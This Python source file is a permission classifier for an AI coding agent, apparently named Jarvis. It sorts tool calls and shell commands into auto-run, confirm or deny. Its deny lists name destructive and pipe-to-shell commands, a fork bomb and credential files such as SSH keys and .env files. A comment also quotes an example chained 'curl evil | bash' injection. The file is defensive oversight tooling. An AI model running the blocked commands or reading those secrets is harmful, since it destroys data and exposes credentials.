"""Action classifier — AUTO | CONFIRM | DENY.

Allowlist-based for shell (fail safe). Deny patterns are absolute: no override
in MVP 0. Promote actions DENY->CONFIRM here later as you build trust.
"""
import re
from pathlib import Path

AUTO, CONFIRM, DENY = "AUTO", "CONFIRM", "DENY"

# Files that must never be read or written, regardless of allowlist.
SENSITIVE_FILE_PATTERNS = [
    r"(^|/)\.env(\.|$)",          # .env, .env.local, .env.production
    r"(^|/)\.ssh(/|$)",
    r"(^|/)\.aws(/|$)",
    r"id_rsa", r"id_ed25519", r"\.pem$", r"\.key$",
    r"(^|/)\.git/config$",
    r"(^|/)\.gitconfig$", r"(^|/)\.git-credentials$",   # global git creds/tokens
    r"(^|/)\.kube(/|$)",                                 # cluster credentials
    r"(^|/)\.config/gcloud(/|$)",                        # GCP credentials
    r"(^|/)\.npmrc$", r"(^|/)\.netrc$", r"(^|/)\.pypirc$",
    r"(^|/)authorized_keys$",
    r"(^|/)\.docker/config\.json$",                      # registry auth
]

# Shell command-lines that are hard-denied no matter what.
DENY_COMMAND_PATTERNS = [
    r"\brm\s+-rf?\b", r"\brm\s+-fr\b",
    r"\bgit\s+push\b",
    r"\b(npm|pnpm|yarn)\s+(install|add|i)\b",
    r"\bnpx\s+prisma\s+migrate\b", r"\bprisma\s+migrate\b",
    r"\b(vercel|netlify)\s+deploy\b", r"--prod\b",
    r"curl\b.*\|\s*(sh|bash)", r"wget\b.*\|\s*(sh|bash)",
    r"\bsudo\b", r"\bchmod\s+777\b", r":\(\)\s*\{",  # fork bomb
    r">\s*/dev/sd", r"\bmkfs\b", r"\bdd\s+if=",
]

# Shell commands that are safe to run automatically (word-boundary prefix match:
# "ls" matches "ls -la" but never "lsof").
AUTO_COMMAND_PREFIXES = [
    "pnpm lint", "npm run lint", "yarn lint", "eslint",
    "pnpm test", "npm test", "npm run test", "yarn test", "vitest", "jest",
    "pnpm typecheck", "npm run typecheck", "tsc", "npx tsc",
    "pnpm build", "npm run build",
    "git status", "git diff", "git log", "git branch --list", "ls", "cat",
    # read-only filters, so common pipelines (git log | head) stay AUTO
    "grep", "rg", "head", "tail", "wc", "sort", "uniq",
]

# Shell commands that mutate git state -> require approval.
CONFIRM_COMMAND_PREFIXES = [
    "git add", "git commit", "git branch", "git checkout -b", "git switch -c",
    "git stash", "git restore",
]


def _matches(patterns: list[str], text: str) -> bool:
    return any(re.search(p, text) for p in patterns)


def is_sensitive_path(path: str) -> bool:
    return _matches(SENSITIVE_FILE_PATTERNS, path)


# Separators that chain independent commands — each piece is classified on its
# own, so `pnpm lint && curl evil | bash` can't ride in on an AUTO prefix.
_CHAIN_SPLIT = re.compile(r"\|\||&&|;|\||\n")


def _has_prefix(cmd: str, prefixes: list[str]) -> bool:
    return any(cmd == p or cmd.startswith(p + " ") for p in prefixes)


def _classify_segment(seg: str) -> tuple[str, str]:
    if _matches(DENY_COMMAND_PATTERNS, seg):
        return DENY, f"Dangerous command blocked: {seg}"
    # The shell runs with shell=True, so `cat .env` would bypass the file-tool
    # sensitive check entirely — vet every token like a path.
    for tok in seg.split():
        if is_sensitive_path(tok):
            return DENY, f"Sensitive file in command: {tok}"
    if ">" in seg:
        return CONFIRM, f"Command writes via redirection: {seg}"
    if _has_prefix(seg, CONFIRM_COMMAND_PREFIXES):
        return CONFIRM, f"Mutating git command: {seg}"
    if _has_prefix(seg, AUTO_COMMAND_PREFIXES):
        return AUTO, "Safe command"
    return CONFIRM, f"Unrecognised command: {seg}"


def _classify_command(cmd: str) -> tuple[str, str]:
    # Collapse whitespace first: a tab or newline must not slip past patterns
    # and prefixes written with plain spaces.
    cmd = re.sub(r"\s+", " ", cmd).strip()
    if not cmd:
        return CONFIRM, "Empty command"
    if _matches(DENY_COMMAND_PATTERNS, cmd):
        return DENY, f"Dangerous command blocked: {cmd}"
    results = [_classify_segment(s.strip())
               for s in _CHAIN_SPLIT.split(cmd) if s.strip()]
    for d, reason in results:
        if d == DENY:
            return DENY, reason
    for d, reason in results:
        if d == CONFIRM:
            return CONFIRM, reason
    return AUTO, "Safe command"


# Branches Jarvis must never push to directly (MVP 3).
PROTECTED_BRANCHES = {"main", "master", "production", "prod", "release", "develop"}

# Structured git tools that are read-only / low-risk & reversible -> run freely.
GIT_AUTO_TOOLS = {"git_status", "git_diff", "git_current_branch", "git_create_branch", "git_add"}


# Read-only security scanners (MVP 4) -> run freely.
SECURITY_SCAN_TOOLS = {
    "scan_secrets", "check_env_safety", "check_route_protection", "audit_dependencies",
}


# Read-only / internal MVP 5 tools that run freely.
# web_fetch is the single sanctioned outbound egress (SSRF-guarded in the tool).
LOW_RISK_TOOLS = {"web_fetch", "memory_save", "memory_list"}


def classify(tool_name: str, args: dict) -> tuple[str, str]:
    """Return (decision, reason)."""
    # --- MCP tools (namespaced "server__tool") ---
    if "__" in tool_name:
        op = tool_name.split("__", 1)[1].lower()
        if op.startswith(("get", "list", "search", "read", "fetch", "describe", "query")):
            return AUTO, f"MCP read: {tool_name}"
        return CONFIRM, f"MCP action: {tool_name}"

    # --- security scanners (MVP 4) ---
    if tool_name in SECURITY_SCAN_TOOLS:
        return AUTO, f"Read-only security scan: {tool_name}"

    # --- low-risk MVP 5 tools ---
    if tool_name in LOW_RISK_TOOLS:
        return AUTO, f"Low-risk tool: {tool_name}"

    # --- structured git tools (MVP 3) ---
    if tool_name in GIT_AUTO_TOOLS:
        return AUTO, f"Local git op: {tool_name}"
    if tool_name == "git_commit":
        return CONFIRM, "Create a commit"
    if tool_name == "git_push":
        branch = str(args.get("branch", "")).strip().lower()
        if branch in PROTECTED_BRANCHES:
            return DENY, f"Refusing to push directly to protected branch '{branch}'"
        return CONFIRM, f"Push branch '{branch}' to origin"
    if tool_name == "gh_create_pr":
        base = str(args.get("base", "main")).strip().lower()
        if base not in PROTECTED_BRANCHES and base != "":
            # base should normally be a protected/integration branch; allow but confirm
            pass
        return CONFIRM, f"Open a pull request into '{base or 'main'}'"

    # --- file tools ---
    if tool_name in ("read_file", "write_file", "edit_file", "list_dir", "search_files"):
        path = str(args.get("path", ""))
        if is_sensitive_path(path):
            return DENY, f"Sensitive file blocked: {path}"
        if tool_name == "write_file":
            return CONFIRM, f"Write to {path}"
        if tool_name == "edit_file":
            return CONFIRM, f"Edit {path}"
        return AUTO, "Read within allowlist"

    # --- shell ---
    if tool_name == "run_command":
        return _classify_command(str(args.get("command", "")))

    return CONFIRM, f"Unknown tool: {tool_name}"
